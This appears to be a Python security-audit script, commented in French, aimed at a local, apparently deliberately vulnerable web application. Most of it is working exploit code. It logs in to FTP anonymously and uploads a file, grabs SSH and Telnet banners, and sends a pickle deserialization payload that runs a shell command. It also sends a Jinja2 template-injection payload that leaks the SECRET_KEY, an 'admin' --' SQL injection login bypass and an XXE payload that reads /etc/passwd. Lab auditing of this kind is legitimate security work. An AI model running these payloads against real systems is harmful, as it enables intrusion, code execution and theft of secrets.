import requests
import ftplib
import socket
import pickle
import os
import base64
import time
import sys

# Configuration Cible
TARGET_HOST = "localhost"
TARGET_PORT = 8081
TARGET_URL = f"http://{TARGET_HOST}:{TARGET_PORT}"

# Couleurs pour le rendu
GREEN = "\033[92m"
RED = "\033[91m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
RESET = "\033[0m"

log_file = open("security_audit_report.txt", "w")

def log(type_, title, message, status="INFO"):
    symbol = "?"
    color = RESET
    if status == "SUCCESS":
        symbol = "[+]"
        color = GREEN
    elif status == "FAIL":
        symbol = "[-]"
        color = RED
    elif status == "WARN":
        symbol = "[!]"
        color = YELLOW
    elif status == "INFO":
        symbol = "[*]"
        color = BLUE
    
    line = f"{color}{symbol} [{type_}] {title}: {message}{RESET}"
    print(line)
    log_file.write(f"[{type_}] {title} - {status}: {message}\n")

print(f"{YELLOW}=== DÉBUT DE L'AUDIT AVANCÉ: ARCHITECTURE & LOGIQUE ==={RESET}")
print(f"Cible: {TARGET_URL}\n")

# ==========================================
# 1. VULNÉRABILITÉS ARCHITECTURALES (Docker/Conf)
# ==========================================

# A1: FTP Anonymous Login (CWE-287)
# Le Dockerfile configure vsftpd pour autoriser l'anonyme
def check_ftp_anonymous():
    try:
        ftp = ftplib.FTP()
        ftp.connect(TARGET_HOST, 2121)
        res = ftp.login('anonymous', 'anonymous')
        if "230" in res:
            log("ARCH", "FTP Weak Config", "Login Anonymous SUCCESS", "SUCCESS")
            # Tentative d'upload
            try:
                with open("pwn_ftp.txt", "w") as f: f.write("HACKED_BY_FTP")
                with open("pwn_ftp.txt", "rb") as f: ftp.storbinary("STOR pwn_ftp.txt", f)
                log("ARCH", "FTP Write Access", "Upload fichier SUCCESS (Risque Defacement/RCE)", "SUCCESS")
                os.remove("pwn_ftp.txt")
            except Exception as e:
                log("ARCH", "FTP Write Access", f"Upload Failed: {e}", "FAIL")
        ftp.quit()
    except Exception as e:
        log("ARCH", "FTP Check", f"Connexion impossible: {e}", "FAIL")

# A2: Services Exposés & Versions (CWE-1341)
def banner_grab(port, service_name):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(2)
        s.connect((TARGET_HOST, port))
        banner = s.recv(1024).decode('utf-8', errors='ignore').strip()
        s.close()
        if banner:
            log("ARCH", f"{service_name} Banner", f"Détecté: {banner}", "WARN")
            if "Ubuntu" in banner or "SSH-2.0" in banner:
                 log("ARCH", f"{service_name} Info Disclosure", "OS Version leaked", "SUCCESS")
        return banner
    except:
        return None

# ==========================================
# 2. VULNÉRABILITÉS LOGIQUES (Code Python)
# ==========================================

sess = requests.Session()

# L1: Insecure Deserialization (CWE-502)
# Exploitation de pickle.loads() dans /deserialize
class RCE_Pickle:
    def __reduce__(self):
        # Commande inversée pour éviter problèmes de pipe
        cmd = "id > /tmp/pwn_pickle_rce.txt" 
        return (os.system, (cmd,))

def exploit_deserialization():
    try:
        # Création payload malveillant
        payload = pickle.dumps(RCE_Pickle())
        
        # Correction: Endpoint /deserialize et paramètre 'data'
        files = {'data': ('exploit.pickle', payload)}
        res = sess.post(f"{TARGET_URL}/deserialize", files=files)
        
        if res.status_code == 200 and "success" in res.text:
             log("LOGIC", "Insecure Deserialization", "Payload Pickle accepté (RCE potentiel)", "SUCCESS")
        else:
             log("LOGIC", "Insecure Deserialization", f"Status: {res.status_code} - Rep: {res.text[:50]}", "WARN")
    except Exception as e:
        log("LOGIC", "Deserialization", str(e), "FAIL")

# L2: SSTI (Server Side Template Injection) (CWE-1336)
# Exploitation de render_template_string() dans /search
def exploit_ssti():
    # Payload Flask/Jinja2 classique pour lire la config
    ssti_payload = "{{ config.items() }}"
    try:
        # Correction: GET request avec paramètre 'q'
        res = sess.get(f"{TARGET_URL}/search", params={'q': ssti_payload})
        if "SECRET_KEY" in res.text or "super_secret_key_123" in res.text:
            log("LOGIC", "SSTI (Template Injection)", "Fuite de SECRET_KEY réussie", "SUCCESS")
        else:
            log("LOGIC", "SSTI", "Pas de fuite détectée", "FAIL")
    except Exception as e:
        log("LOGIC", "SSTI", str(e), "FAIL")

# L3: SQL Injection Auth Bypass (CWE-89)
def exploit_sqli():
    payload = "admin' --"
    try:
        # Utilisation d'un mot de passe quelconque
        res = sess.post(f"{TARGET_URL}/login", data={'username': payload, 'password': 'X'})
        if "Logout" in res.text or "Index" in res.text or "Welcome" in res.text or "Dashboard" in res.text:
            log("LOGIC", "SQL Injection", f"Auth Bypass réussi avec '{payload}'", "SUCCESS")
            return True
        else:
            # Check redirect
            if len(res.history) > 0 and res.history[0].status_code == 302:
                 log("LOGIC", "SQL Injection", f"Auth Bypass réussi (Redirection)", "SUCCESS")
                 return True
            log("LOGIC", "SQL Injection", "Échec Auth Bypass", "FAIL")
            return False
    except:
        return False

# L4: XXE via XML Parser (CWE-611)
def exploit_xxe():
    xxe_payload = """<?xml version="1.0" encoding="ISO-8859-1"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
    <!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
    <root><data>&xxe;</data></root>"""
    
    try:
        # Correction: Paramètre 'xml' en POST data
        res = sess.post(f"{TARGET_URL}/parse_xml", 
                       data={'xml': xxe_payload})
        if "root:x:0:0" in res.text:
            log("LOGIC", "XXE Injection", "Lecture /etc/passwd réussie", "SUCCESS")
        else:
            log("LOGIC", "XXE Injection", "Pas de retour du fichier (Contenu: " + res.text[:50] + "...", "INFO")
    except Exception as e:
        log("LOGIC", "XXE", str(e), "FAIL")

# EXECUTION
if __name__ == "__main__":
    
    # 1. Architecture Checks
    print(f"\n{BLUE}[*] Scan Architectural...{RESET}")
    check_ftp_anonymous()
    banner_grab(2222, "SSH") # Port 2222 mappé vers 22
    banner_grab(2323, "Telnet") # Port 2323 mappé vers 23
    
    # 2. Logic Checks
    print(f"\n{BLUE}[*] Scan Logique Applicatif...{RESET}")
    
    # Authentification d'abord (nécessaire pour certains endpoints sauf si vuln sans auth)
    # SSTI est souvent accessible sans auth sur search
    exploit_ssti()
    
    # Deserialization souvent auth requise ou non, vérifions
    exploit_deserialization()
    
    # XXE
    exploit_xxe()
    
    # Login SQLi
    is_admin = exploit_sqli()
    
    log_file.close()
    print(f"\n{YELLOW}Audit terminé. Rapport complet dans security_audit_report.txt{RESET}")
